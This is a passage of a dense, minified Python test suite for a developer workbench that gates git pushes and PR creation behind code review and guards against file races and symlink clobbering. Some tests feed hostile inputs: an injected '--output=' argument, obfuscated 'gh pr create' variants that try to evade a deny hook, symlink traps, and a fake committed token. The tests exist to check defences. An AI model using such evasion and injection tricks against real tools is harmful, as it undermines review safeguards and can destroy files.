 import wbverify as _wbv;a=_ec(c);d=REAL_GIT;_inst_ok(a);r=_lbin(c,_S6);s=_lbin(c,_S7);l=str(c/_S4/_S43);t=_load_script("cr_r16",REPO/"bin"/_S6);u=_load_script("arch_r16",REPO/"bin"/_S14);m=_load_script("wbrun_r16",REPO/"bin"/_S66);j=_load_script("inst_r16",REPO/_D8);e=c/"s16";e.mkdir();(e/_J7).write_text("NEW\n");A=c/_S39/"d16";A.mkdir(parents=True);(A/"existing.txt").write_text("ORIG_V1\n");n,o,p=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(c/_A1),str(c),str(c/"st16")
 try:v=u.main([str(e),str(A),_S75],_after_scan_hook=lambda:(A/"existing.txt").write_text("EDITED_DURING_SCAN\n"),)
 finally:
  if n is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=n
  if o is not None:os.environ["HOME"]=o
  if p is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=p
 assert v==2 and(A/"existing.txt").read_text()=="EDITED_DURING_SCAN\n";f=c/"gap-hooks";f.mkdir();_stub(f/_C2,"#!/bin/sh\necho OLD_ALLOW\nexit 0\n");_stub(f/_S3,"#!/bin/sh\necho NEW_REJECT >&2\nexit 1\n");_wbv.install_pre_push_hook_at(f,s);assert(f/"pre-push.wb-chained.3").is_file()and not(f/_S8).exists();q=_wbv.discover_chained_pre_push_hooks(str(c),invoked_hook=str(f/_S3));assert q and q[-1].name=="pre-push.wb-chained.3";k=c/"b16.git";b=c/"code"/"p16";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(k,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,k,a);(b/_S91).write_text("build -diff\n");_stub(b/"build",_P1);_gac(b,a,"init",".");_push_seed(b,a,"main");_g(d,b,a,_S21,"-q","-b",_P7);(b/"dev_only.rs").write_text("pub fn dev() {}\n");_gac(b,a,"dev advance","dev_only.rs");_push_seed(b,a,_P7);_g(d,b,a,_S21,"-q","main");(b/"main_a2.rs").write_text("pub fn a2() {}\n");_gac(b,a,"main A2","main_a2.rs");_g(d,str(b),dict(a,REVIEW_SKIP="seed"),"push","-q",_S34,"main");_g(d,b,a,_B1,"set-head",_S34,"main");_g(d,b,a,_S21,"-q","-b","feat16",_S48);_stub(b/"build","#!/bin/sh\necho SECRET_BUILD_STEP_V2\n");_gac(b,a,"update build script","build");ab,w=t.read_diff(str(b),_S1);assert "+echo SECRET_BUILD_STEP_V2" in w;_stub_cdx_ok(c);assert _rc0([r,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],a);assert _run_t([l],a,input=json.dumps({_S13:"s16","cwd":str(b),_S19:"Bash",_S15:{_S36:_K9}})).stdout=="";_run_ok([d,_T2,str(k),"symbolic-ref","HEAD","refs/heads/develop"],a);x=_run_t([l],a,input=json.dumps({_S13:"s16","cwd":str(b),_S19:"Bash",_S15:{_S36:"gh pr create --title stale-default"}}));assert "deny" in x.stdout;y=m.extract_selected_adapter_records_from_lines(['{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.1"}','{"event":"selected_adapter","name":"RTX","device_type":"DiscreteGpu","backend":"Vulkan","driver":"NVIDIA","driver_info":"550.2"}','{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}',]);z,aa=m.verify_adapter_records(_S51,y);assert not z;h=c/"priv-cfg-dir";h.mkdir();g=h/_E0;g.write_text("# Private Header\n");os.chmod(g,0o600);i=c/"symlink-victim.txt";i.write_text("UNTOUCHED\n");(h/f".AGENTS.md.{os.getpid()}.tmp").symlink_to(i);(h/f".AGENTS.md.rollback-{os.getpid()}.tmp").symlink_to(i);_x=os.umask(0o022)
 try:_l=j._snapshot_single_path(g);j._upsert_block(g,"workbench rule",dry=False);assert(g.lstat().st_mode&0o777)==0o600;j._restore_single_path(g,_l);assert(g.lstat().st_mode&0o777)==0o600
 finally:os.umask(_x)
 assert i.read_text()=="UNTOUCHED\n"
def test_r17_reg(tmp_path:Path):
 b=tmp_path;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;import wbverify as _wbv;A=_ec(b);c=REAL_GIT;_inst_ok(A);m=_lbin(b,_S6);e=_lbin(b,_S7);g=str(b/_S4/_S43);r=str(b/_S4/_S71);s=_load_script("cr_r17",REPO/"bin"/_S6);t=_load_script("wbrun_r17",REPO/"bin"/_S66);n=b/"b17.git";a=b/"code"/"p17";a.parent.mkdir(parents=True,exist_ok=True);_init_bare(n,A);_run_ok([c,"init","-q","-b","main",str(a)],A);_setup_repo_cfg(a,n,A);_stub(a/_J4,_P1);_gac(a,A,"init",".");_push_seed(a,A,"main");_stub(a/_J4,"#!/bin/sh\necho EXECUTABLE_SO_SCRIPT_DELTA\n");_gac(a,A,"update build.so",_J4);z,u=s.read_diff(str(a),_S1);assert "+echo EXECUTABLE_SO_SCRIPT_DELTA" in u;h="#!/bin/sh\necho 'USER_PERM_GATE_REJECT' >&2\nexit 1\n";(a/_S44/_S3).write_text(h);os.chmod(a/_S44/_S3,0o644);assert _rc0([e,_S38,_S30,str(a),_S16],A);(a/_S44/_S3).write_text(h);os.chmod(a/_S44/_S3,0o755);assert _rc0([e,_S38,_S30,str(a),_S16],A);_stub_cdx_ok(b);assert _rc0([m,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,_S1],A);o=_run_t([c,"-C",str(a),"push",_S34,"main"],A);assert o.returncode!=0 and "USER_PERM_GATE_REJECT" in o.stderr;(a/_S44/_S3).write_text(h);os.chmod(a/_S44/_S3,0o644);assert _rc0([e,_S38,_S30,str(a),_S16],A);assert _rc0([c,"-C",str(a),"push",_S34,"main"],A);assert _rc0([e,_S20,_S30,str(a)],A);assert((a/_S44/_S3).lstat().st_mode&0o111)==0;v=_run_t([g],A,input=json.dumps({_S13:"s17","cwd":str(a),_S19:"Bash",_S15:{_S36:"'g'h pr create --title t"}}));assert "deny" in v.stdout;_g(c,str(a),dict(A,REVIEW_SKIP="seed"),"push","-q",_S34,"HEAD:refs/heads/origin/main");(a/"m2.rs").write_text("pub fn b() {}\n");_gac(a,A,"main B","m2.rs");_g(c,str(a),dict(A,REVIEW_SKIP="seed"),"push","-q",_S34,"main");_g(c,a,A,"fetch","-q",_S34);_g(c,a,A,_S21,"-q","-b","feat-lit",_S48);(a/"m3.rs").write_text("pub fn c() {}\n");_gac(a,A,"feat C","m3.rs");assert _rc0([m,_S9,_A0,_S32,"code",_S33,"g",_S30,str(a),_S35,"refs/remotes/origin/main...HEAD"],A);assert _run_t([g],A,input=json.dumps({_S13:"s17","cwd":str(a),_S19:"Bash",_S15:{_S36:"gh pr create --base main --title ok"}})).stdout=="";w=_run_t([g],A,input=json.dumps({_S13:"s17","cwd":str(a),_S19:"Bash",_S15:{_S36:"gh pr create --base origin/main --title wrong-base"}}));assert "deny" in w.stdout;f=b/"vic17.txt";f.write_text("SAFE\n");d=b/"v-dir"/"Page.md";d.parent.mkdir();(d.parent/f".Page.md.{os.getpid()}.tmp").symlink_to(f);_wbvault._write_fsync_replace(d,b"hello\n");i=b/"hd17";i.mkdir();(i/f".pre-push.{os.getpid()}.tmp").symlink_to(f);_wbv.install_pre_push_hook_at(i,e);assert f.read_text()=="SAFE\n" and(f.lstat().st_mode&0o111)==0;p=b/"code"/"p17-two";_run_ok([c,"init","-q","-b","main",str(p)],A);j=b/"ov-mem17";j.mkdir();(j/"untagged_priv.md").write_text("---\nname: 'Priv'\ndescription: 'D'\ntype: feedback\ntriggers: 'cargo'\n---\nUNTAGGED_PRIVATE_LEAK\n")
 for C in(a,p):x=_run_t([r],dict(A,FACTORIO_WB_MEMORY_DIR=str(j)),input=json.dumps({_E3:_B2,_S13:f"m-{C.name}","cwd":str(C),_A9:"run cargo test build"}));assert "UNTAGGED_PRIVATE_LEAK" not in x.stdout
 k=b/"orca-fail-home";l=k/_S83/"orca-cli"/_S53;l.parent.mkdir(parents=True);l.write_text("ORIG_USER_ORCA_SKILL\n");B=b/"obin17";B.mkdir();_stub(B/"orca",NL.join([_S23,_S81,_S88,_S46,_A2,_S56,"    p = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md'","    p.parent.mkdir(parents=True, exist_ok=True)","    p.write_text('PARTIAL_BROKEN_ORCA_WRITE\\n', encoding='utf-8')",_M9,_F9,"",]),);q=dict(_env(k),CODEX_HOME=str(k/_S60),PATH=f"{B}:{A['PATH']}");assert _rc0([str(REPO/_S5)],q);assert _run_c([str(REPO/_S5),_A4],dict(q,WB_SIMULATE_CHECK_FAIL="1")).returncode!=0;assert l.read_text()=="ORIG_USER_ORCA_SKILL\n";y,_=t.verify_adapter_records(_S51,[{"name":"GenericAdapter","device_type":"DiscreteGpu","backend":"Vulkan","driver":"Mesa","driver_info":"Mesa 24.2.0 (llvmpipe, LLVM 18)",}]);assert not y
def test_r18_reg(tmp_path):
 a=tmp_path;import sys as _sys
 if str(REPO/'lib')not in _sys.path:_sys.path.insert(0,str(REPO/'lib'))
 import wbclean as _wbc_clean;B=_ec(a);d=REAL_GIT;_inst_ok(B);q=_lbin(a,_S6);m=_lbin(a,_S7);ag=str(a/_S4/_S43);ab=_load_script('cr_r18',REPO/'bin'/_S6);_p=_load_script('arch_r18',REPO/'bin'/_S14);g=_load_script('wbs_r18',REPO/'bin'/_S27);r=a/'b18.git';b=a/'code'/'p18';b.parent.mkdir(parents=True,exist_ok=True);_init_bare(r,B);_run_ok([d,'init','-q','-b','main',str(b)],B);_setup_repo_cfg(b,r,B);(b/_S91).write_text('*.sig -diff\n');_stub(b/'verify.sig',_P1);_gac(b,B,'init','.');_push_seed(b,B,'main')
 for _q in('gh 2>>errors.log pr create --title t','gh pr 2>&1 create --title t','gh <&0 pr create --title t'):ai=_run_t([ag],B,input=json.dumps({_S13:'s18','cwd':str(b),_S19:'Bash',_S15:{_S36:_q}}));assert 'deny' in ai.stdout
 A=a/'do-not-truncate.txt';A.write_text('KEEP_INTACT\n');aj=_run_t([q,_S32,'code',_S33,'g',_S30,str(b),f'--diff=--output={A}',_C9],B);assert aj.returncode!=0 and A.read_text()=='KEEP_INTACT\n';_stub(b/'verify.sig','#!/bin/sh\necho EXEC_SIG_SCRIPT_V2\n');_gac(b,B,'update verify.sig','verify.sig');ap,ao=ab.read_diff(str(b),_S1);assert '+echo EXEC_SIG_SCRIPT_V2' in ao
 if hasattr(os,'geteuid')and os.geteuid()!=0:
  s="#!/bin/sh\necho 'OWNER_EXEC_0700_REJECT' >&2\nexit 1\n";h=b/_S44/_S3;h.write_text(s);os.chmod(h,1);assert _rc0([m,_S38,_S30,str(b),_S16],B);h.write_text(s);os.chmod(h,448);assert _rc0([m,_S38,_S30,str(b),_S16],B);_stub_cdx_ok(a);assert _rc0([q,_S9,_A0,_S32,'code',_S33,'g',_S30,str(b),_S35,_S1],B);t=_run_t([d,'-C',str(b),'push',_S34,'main'],B);assert t.returncode!=0 and 'OWNER_EXEC_0700_REJECT' in t.stderr;assert _rc0([m,_S20,_S30,str(b)],B);h.unlink(missing_ok=True)
  for al in(b/_S44).glob(_D3):al.unlink()
 f=a/'u18-h';c=dict(_env(f),CODEX_HOME=str(f/_S60));assert _rc0([str(REPO/_S5)],c);u=str(f/_S22/_S7);i=f/'code'/'unrelated-repo';i.parent.mkdir(parents=True,exist_ok=True);_run_ok([d,'init','-q','-b','main',str(i)],c);_stub(i/_S44/_S8,_Q3);n=f/'code'/'inc-repo';_run_ok([d,'init','-q','-b','main',str(n)],c);C=a/'inc-hooks-dir';C.mkdir();v=a/'inc-gitcfg';v.write_text(f'[core]\n\thooksPath = {C}\n');_g(d,n,c,_S31,_S37,'include.path',str(v));assert _rc0([u,_S38,_S30,str(n)],c);e=f/'code'/'wtcfg-repo';_run_ok([d,'init','-q','-b','main',str(e)],c);_g(d,e,c,_S31,_S50,_B3);_g(d,e,c,_S31,_S52,'T');_g(d,e,c,_S49,_Q2,'-q','-m','init');_g(d,e,c,_S31,_S62,'true');o=a/'wt-hooks-dir';o.mkdir();_g(d,e,c,_S31,_S98,_S2,str(o));assert _rc0([u,_S38,_S30,str(e)],c);assert _rc0([str(REPO/_S5),_S20],c);assert not(i/_S44/_S3).exists()and(i/_S44/_S8).is_file();assert not(C/_S3).exists();assert not(o/_S3).exists();s18=a/'s18';s18.mkdir();(s18/_E7).write_text('1\n');j=a/_S39/'d18';w,x,y=(os.environ.get(_S11),os.environ.get('HOME'),os.environ.get(_S0));os.environ[_S11],os.environ['HOME'],os.environ[_S0]=(str(a/_A1),str(a),str(a/'st18'))
 try:_y=_p.main([str(s18),str(j)],_after_scan_hook=lambda:(s18/'late_work.txt').write_text('LATE\n'))
 finally:
  if w is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=w
  if x is not None:os.environ['HOME']=x
  if y is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=y
 assert _y==2 and(not j.exists());k=a/'wt-dist18';(k/'dist').mkdir(parents=True);(k/'dist'/'out.zip').write_bytes(b'ZIP_DATA_18');ac=_wbc_clean.inspect_unique_dist_artifacts(k,None);am,af,ad=_wbc_clean.preserve_dist_artifacts(k,ac,a/'pres18');assert am and(not ad)and((a/'pres18'/'dist'/'out.zip').read_bytes()==b'ZIP_DATA_18');l=a/'oh18';D=a/'ob18';D.mkdir();_stub(D/'orca',NL.join([_S23,_S81,_S88,_S46,_A2,_S56,"    d = Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli'",'    d.mkdir(parents=True, exist_ok=True)',"    (d / 'SKILL.md').write_text('BROKEN\\n', encoding='utf-8')","    (d / 'concurrent_user_note.md').write_text('KEEP_ME\\n', encoding='utf-8')",_M9,_F9,'']));ae=dict(_env(l),CODEX_HOME=str(l/_S60),PATH=f"{D}:{B['PATH']}");assert _rc0([str(REPO/_S5)],ae);assert(l/_S83/'orca-cli'/'concurrent_user_note.md').read_text()=='KEEP_ME\n';assert not(l/_S83/'orca-cli'/_S53).exists();p=a/'many-refs-git';z=p/'refs'/'heads';z.mkdir(parents=True);(p/'HEAD').write_text('ref: refs/heads/b0\n')
 for E in range(2000):(z/f'b{E}').write_text('a'*40+'\n')
 _x=g._Deadline(g.time.perf_counter()-10.0,1.0,deep=False);an=g.time.perf_counter();assert g._read_refs_pure_python(str(p),{},dl=_x)is None;assert g.time.perf_counter()-an<0.05
def test_r19_reg(tmp_path):
 tp=tmp_path;c=_env(tp);assert c[_J8]==str(tp/'.local/share');c[_S74]=str(tp/_S60);b=REAL_GIT;_inst_ok(c);o=_lbin(tp,_S6);p=_lbin(tp,_S7);x=str(tp/_S4/_S43);D=_load_script('cr_r19',REPO/'bin'/_S6);v=_load_script('arch_r19',REPO/'bin'/_S14);f=_load_script('wbs_r19',REPO/'bin'/_S27);h=_load_script('wbrun_r19',REPO/'bin'/_S66);E=tp/'b19.git';a=tp/'code'/'p19';a.parent.mkdir(parents=True,exist_ok=True);_init_bare(E,c);_run_ok([b,'init','-q','-b','main',str(a)],c);_setup_repo_cfg(a,E,c);(a/_S91).write_text('vendor/custom_builder -diff\n');(a/'vendor').mkdir();(a/'vendor'/_N9).write_text("print('BUILDER_V1')\n");os.chmod(a/'vendor'/_N9,420);_gac(a,c,'init','.');_push_seed(a,c,'main');d=a/_S44;assert not(d/_S3).exists();_stub(d/_S8,"#!/bin/sh\necho 'STALE_BACKUP_EXECUTED' >&2\nexit 1\n");assert _rc0([p,_S38,_S30,str(a),_S16],c);(a/'vendor'/_N9).write_text("print('BUILDER_V2_EXPOSED')\n");os.chmod(a/'vendor'/_N9,420);_gac(a,c,'update custom_builder','vendor/custom_builder');a0,L=D.read_diff(str(a),_S1);assert "+print('BUILDER_V2_EXPOSED')" in L;_stub_cdx_ok(tp);assert _rc0([o,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,_S1],c);y=_run_t([b,'-C',str(a),'push',_S34,'main'],c);assert y.returncode==0 and 'STALE_BACKUP_EXECUTED' not in y.stderr;assert _rc0([p,_S20,_S30,str(a)],c);assert not(d/_S3).exists()and(d/_S8).is_file();j=tp/'wt-override-hooks';j.mkdir();_g(b,a,c,_S31,_S62,'true');_g(b,a,c,_S31,_S98,_S2,str(j));z=_run_t([p,_S38,_S30,str(a),_S16],c);assert z.returncode!=0;assert not(d/_S3).exists();assert not(d/_C0).exists();_g(b,a,c,_S31,_S98,_S89,_S2);_g(b,str(a),dict(c,REVIEW_SKIP='seed'),'push','-q',_S34,'HEAD:refs/heads/origin/main');(a/'b2.rs').write_text('pub fn b2() {}\n');_gac(a,c,'advance main','b2.rs');_g(b,str(a),dict(c,REVIEW_SKIP='seed'),'push','-q',_S34,'main');_g(b,a,c,'fetch','-q',_S34);_g(b,a,c,_S21,'-q','-b','feat-ghmb',_S48);(a/'f.rs').write_text('pub fn f() {}\n');_gac(a,c,'feat','f.rs');_push_seed(a,c,'feat-ghmb');_g(b,a,c,_S31,'branch.feat-ghmb.gh-merge-base',_S48);assert _rc0([o,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,'refs/remotes/origin/main...HEAD'],c);q=_run_t([x],c,input=json.dumps({_S13:'s19','cwd':str(a),_S19:'Bash',_S15:{_S36:_S72}}));assert 'deny' in q.stdout;assert _rc0([o,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,'refs/remotes/origin/origin/main...HEAD'],c);k=_run_t([x],c,input=json.dumps({_S13:'s19','cwd':str(a),_S19:'Bash',_S15:{_S36:_S72}}));assert k.returncode==0 and k.stdout=='';G=tp/'s19';G.mkdir();f19=G/'note.txt';f19.write_text('AAAA\n');K=tp/_S39/'d19'
 def _same_size_rewrite():
  a=f19.stat()
  with open(f19,'r+b')as wf:wf.seek(0);wf.write(b'BBBB\n');wf.flush()
  os.utime(f19,ns=(a.st_atime_ns,a.st_mtime_ns))
 t,C,u=(os.environ.get(_S11),os.environ.get('HOME'),os.environ.get(_S0));os.environ[_S11],os.environ['HOME'],os.environ[_S0]=(str(tp/_A1),str(tp),str(tp/'st19'))
 try:J=v.main([str(G),str(K)],_before_publish_hook=_same_size_rewrite)
 finally:
  if t is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=t
  if C is not None:os.environ['HOME']=C
  if u is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=u
 assert J==2 and(not K.exists());e=tp/'ext-orca-target';e.mkdir();(e/_S53).write_text(_G7);m=tp/'sym-orca-home';(m/_S83).mkdir(parents=True);(m/_S83/'orca-cli').symlink_to(e);A=tp/'ob19';A.mkdir();_stub(A/'orca',NL.join([_S23,_S81,_S88,_S46,_A2,_S56,"    (Path(os.environ['HOME']) / '.agents' / 'skills' / 'orca-cli' / 'SKILL.md').write_text('CLOBBERED\\n', encoding='utf-8')",_M9,_F9,'']));r=_run_t([str(REPO/_S5)],dict(_env(m),CODEX_HOME=str(m/_S60),PATH=f"{A}:{c['PATH']}"));assert r.returncode!=0;assert(e/_S53).read_text()==_G7;i=tp/'many-refs19';F=i/'refs'/'heads';F.mkdir(parents=True);(i/'HEAD').write_text('ref: refs/heads/b0\n')
 for H in range(2000):(F/f'b{H}').write_text('b'*40+'\n')
 w=f._Deadline(f.time.perf_counter()-10.0,1.0,deep=False);I=f.time.perf_counter();assert f._collect_common_refs(str(i),0.05,{},None,dl=w,skip_pure_python=True)is None;assert f.time.perf_counter()-I<0.02;n=tp/'no-newline-adapter.log';l='{"event":"selected_adapter","name":"llvmpipe","device_type":"Cpu","backend":"Vulkan","driver":"llvmpipe","driver_info":"Mesa"}';n.write_text('starting renderer...\n'+l);g=list(h._iter_log_lines(str(n)));assert g==['starting renderer...',l];s=h.extract_selected_adapter_records_from_lines(g);B,_=h.verify_adapter_records(_S59,s);assert B
def test_r20_reg(tmp_path):
 tp=tmp_path;d=_ec(tp);b=REAL_GIT;_inst_ok(d);B=_lbin(tp,_S6);L=_lbin(tp,_S7);H=str(tp/_S4/_S43);y=_lbin(tp,_S27);C=_load_script('cr_r20',REPO/'bin'/_S6);w=_load_script('arch_r20',REPO/'bin'/_S14);g=_load_script('wbrun_r20',REPO/'bin'/_S66);j=_load_script('inst_r20',REPO/_D8);G=tp/'b20.git';a=tp/'code'/'p20';a.parent.mkdir(parents=True,exist_ok=True);_init_bare(G,d);_run_ok([b,'init','-q','-b','main',str(a)],d);_setup_repo_cfg(a,G,d);(a/_J4).write_text('# non-exec sh build.so v1\necho v1\n');os.chmod(a/_J4,420);_gac(a,d,'init','.');_push_seed(a,d,'main');(a/_J4).write_text('# non-exec sh build.so v2\necho NON_EXEC_SO_SCRIPT_V2\n');os.chmod(a/_J4,420);_gac(a,d,'update 100644 build.so',_J4);N,K=C.read_diff(str(a),_S1);assert '+echo NON_EXEC_SO_SCRIPT_V2' in K;m=tp/'u20-h';h=dict(_env(m),CODEX_HOME=str(m/_S60));assert _rc0([str(REPO/_S5)],h);D=str(m/_S22/_S7);f=m/'code'/'registered-none-repo';f.parent.mkdir(parents=True,exist_ok=True);_run_ok([b,'init','-q','-b','main',str(f)],h);c=tp/'cust-none-hd';c.mkdir();_stub(c/_S8,'#!/bin/sh\necho STALE\nexit 1\n');_g(b,f,h,_S31,_S37,_S2,str(c));assert _rc0([D,_S38,_S30,str(f)],h);(c/_S3).unlink();assert _rc0([str(REPO/_S5),_S20],h);assert not(c/_S3).exists()and(c/_S8).is_file();o='feat\xa0nbsp';_g(b,str(a),dict(d,REVIEW_SKIP='seed'),'push','-q',_S34,'main');_g(b,a,d,_S21,'-q','-b',o);(a/'u1.rs').write_text('pub fn u1() {}\n');_gac(a,d,'u1','u1.rs');(a/'u2.rs').write_text('pub fn u2() {}\n');_gac(a,d,'unreviewed remote u2','u2.rs');_g(b,str(a),dict(d,REVIEW_SKIP='seed'),'push','-q','-u',_S34,o);_g(b,a,d,_B8,'-q',_A6,_N5);_stub_cdx_ok(tp);assert _rc0([B,_S9,_A0,_S32,'code',_S33,'g',_S30,str(a),_S35,_S1],d);z=_run_t([H],d,input=json.dumps({_S13:'s20','cwd':str(a),_S19:'Bash',_S15:{_S36:_S24}}));assert 'deny' in z.stdout;s20=tp/'s20-lab';s20_new=tp/'s20-new';s20_old=tp/'s20-displaced';s20.mkdir();s20_new.mkdir();(s20/'v1.txt').write_text('OLD_LAB\n');(s20_new/'v2.txt').write_text('NEW_LAB\n');J=tp/_S39/'d20'
 def _replace_src_root():
  os.rename(s20,s20_old);os.rename(s20_new,s20)
 u,A,v=(os.environ.get(_S11),os.environ.get('HOME'),os.environ.get(_S0));os.environ[_S11],os.environ['HOME'],os.environ[_S0]=(str(tp/_A1),str(tp),str(tp/'st20'))
 try:E=w.main([str(s20),str(J)],_before_publish_hook=_replace_src_root)
 finally:
  if u is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=u
  if A is not None:os.environ['HOME']=A
  if v is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=v
 assert E==2 and(not J.exists());i=tp/'c20-home';(i/_S60).mkdir(parents=True);M=i/_S60/_E0;M.write_text('# Original User Rules\n');r,k,l=(os.environ.get('HOME'),os.environ.get(_S74),os.environ.get(_J8));os.environ['HOME'],os.environ[_S74],os.environ[_J8]=(str(i),str(i/_S60),str(i/'.local/share'))
 try:x=j.argparse.Namespace(dry_run=False,symlink=False,harnesses='antigravity,codex',systemd=False,check_after=False,tx_id='');F=j.run_install_with_rollback(x,_before_replace_hook=lambda p:p.write_text(p.read_text()+'CONCURRENT_USER_EDIT_DURING_STAGE\n')if os.path.abspath(str(p))==os.path.abspath(str(M))else None)
 finally:
  if r is not None:os.environ['HOME']=r
  if k is None:os.environ.pop(_S74,None)
  else:os.environ[_S74]=k
  if l is None:os.environ.pop(_J8,None)
  else:os.environ[_J8]=l
 assert F!=0;assert 'CONCURRENT_USER_EDIT_DURING_STAGE' in M.read_text();e=g.extract_selected_adapter_records_from_lines(['INFO bevy_render::renderer: Selected adapter AdapterInfo { name: "RTX 4080", device_type: DiscreteGpu, backend: Vulkan } -> fallback AdapterInfo { name: "llvmpipe", device_type: Cpu, backend: Vulkan }']);I,_=g.verify_adapter_records(_S51,e);assert not I;n=tp/'det-dirty-wt';_g(b,a,d,_S58,'add','-q','--detach',str(n),'HEAD');(n/'untracked_dirty.rs').write_text('fn u() {}\n');q=tp/_S10/'wt'/'cards.json';q.parent.mkdir(parents=True,exist_ok=True);q.write_text(json.dumps({'det-dirty':{'path':str(n)}}));s=_run_t([y],d);t=next((ln for ln in s.stdout.splitlines()if 'det-dirty' in ln),'');assert '[detached]' in t and '1 dirty' in t
def test_r21_reg(tmp_path:Path):
 c=tmp_path;import re as _re;import sys as _sys
 if str(REPO/"lib")not in _sys.path:_sys.path.insert(0,str(REPO/"lib"))
 import wbvault as _wbvault;a=_ec(c);d=REAL_GIT;_inst_ok(a);k=_lbin(c,_S6);h=_lbin(c,_S7);o=_lbin(c,_S76);ao=_lbin(c,_S27);am=str(c/_S4/_S43);_y=_load_script("arch_r21",REPO/"bin"/_S14);l=_load_script("wbrun_r21",REPO/"bin"/_S66);_z=_load_script("inst_r21",REPO/_D8);j=c/"b21.git";b=c/"code"/"p21";b.parent.mkdir(parents=True,exist_ok=True);_init_bare(j,a);_run_ok([d,"init","-q","-b","main",str(b)],a);_setup_repo_cfg(b,j,a);(b/_S17).mkdir();_stub(b/_S17/_S3,"#!/bin/sh\necho 'TRACKED_GITHOOKS_RAN' >&2\nexit 1\n");_gac(b,a,"init tracked githooks",".");_push_seed(b,a,"main");_g(d,b,a,_S31,_S37,_S2,_S17);assert _rc0([h,_S38,_S30,str(b)],a);_d=_run_t([d,"-C",str(b),"status",_N7,"--untracked-files=all"],a).stdout;assert _d=="";(b/_S67).write_text("pub fn ok() -> i32 { 1 }\n");_gac(b,a,"add lib.rs",_S67);_stub_cdx_ok(c);assert _rc0([k,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],a);q=_run_t([d,"-C",str(b),"push",_S34,"main"],a);assert q.returncode!=0 and "TRACKED_GITHOOKS_RAN" in q.stderr;assert _rc0([h,_S20,_S30,str(b)],a);assert _run_t([d,"-C",str(b),_S31,_S37,_A3,_S2],a).stdout.strip()==_S17;_g(d,b,a,_S31,_S37,_S89,_S2);f=c/"ext-enforcing-hooks";f.mkdir();_stub(f/_S3,"#!/bin/sh\necho 'MUST_NOT_SILENTLY_VANISH' >&2\nexit 1\n");_g(d,b,a,_S31,_S37,_S2,str(f));assert _rc0([h,_S38,_S30,str(b)],a);assert(f/_S8).is_file();(f/_S8).unlink();r=_run_t([d,"-C",str(b),"push",_S34,"main"],a);assert r.returncode!=0 and _S8 in r.stderr;s=_run_t([h,_S20,_S30,str(b)],a);assert s.returncode!=0 and _S8 in s.stderr;assert(f/_S3).is_file();_stub(f/_S8,_S12);assert _rc0([h,_S20,_S30,str(b)],a);_g(d,b,a,_S31,_S37,_S89,_S2);t=c/"b21-pushdest.git";_run_ok([d,"clone","-q",_G5,str(j),str(t)],a);_g(d,str(b),dict(a,REVIEW_SKIP="seed"),"push","-q",_S34,"main");_g(d,b,a,_S21,"-q","-b","feat-pushurl");(b/"p1.rs").write_text("pub fn p1() {}\n");_gac(b,a,"p1","p1.rs");_push_seed(b,a,"feat-pushurl");_g(d,b,a,_B1,"set-url","--push",_S34,str(t));(b/"p2.rs").write_text("pub fn p2_unreviewed() {}\n");_gac(b,a,"p2 on pushurl","p2.rs");_g(d,str(b),dict(a,REVIEW_SKIP="seed"),"push","-q",_S34,"feat-pushurl");_g(d,b,a,_B8,"-q",_A6,_N5);assert _rc0([k,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],a);ag=_run_t([am],a,input=json.dumps({_S13:"s21","cwd":str(b),_S19:"Bash",_S15:{_S36:_S24}}));assert "deny" in ag.stdout;_g(d,b,a,_B1,"set-url","--push",_S34,str(j));B="ghp_"+("H"*36);(b/"leak.txt").write_text(f"token={B}\n");_gac(b,a,"accidental secret commit","leak.txt");_g(d,b,a,"rm","-q","leak.txt");(b/"clean_after.rs").write_text("pub fn clean() {}\n");_gac(b,a,"remove secret file without squashing","clean_after.rs");_s=_run_t([k,_S9,_A0,_S32,"code",_S33,"g",_S30,str(b),_S35,_S1],a);assert _s.returncode==3;assert _run_c([d,"-C",str(b),"push",_S34,"HEAD:main"],a).returncode!=0;s21=c/"s21-lab";s21.mkdir();(s21/_E7).write_text("A\n");i=c/_S39/"d21";u,v,w=os.environ.get(_S11),os.environ.get("HOME"),os.environ.get(_S0);os.environ[_S11],os.environ["HOME"],os.environ[_S0]=str(c/_A1),str(c),str(c/"st21")
 try:al=_y.main([str(s21),str(i)],_during_final_recheck_hook=lambda:(s21/"sneaky_tail.txt").write_text("TAIL\n"))
 finally:
  if u is None:os.environ.pop(_S11,None)
  else:os.environ[_S11]=u
  if v is not None:os.environ["HOME"]=v
  if w is None:os.environ.pop(_S0,None)
  else:os.environ[_S0]=w
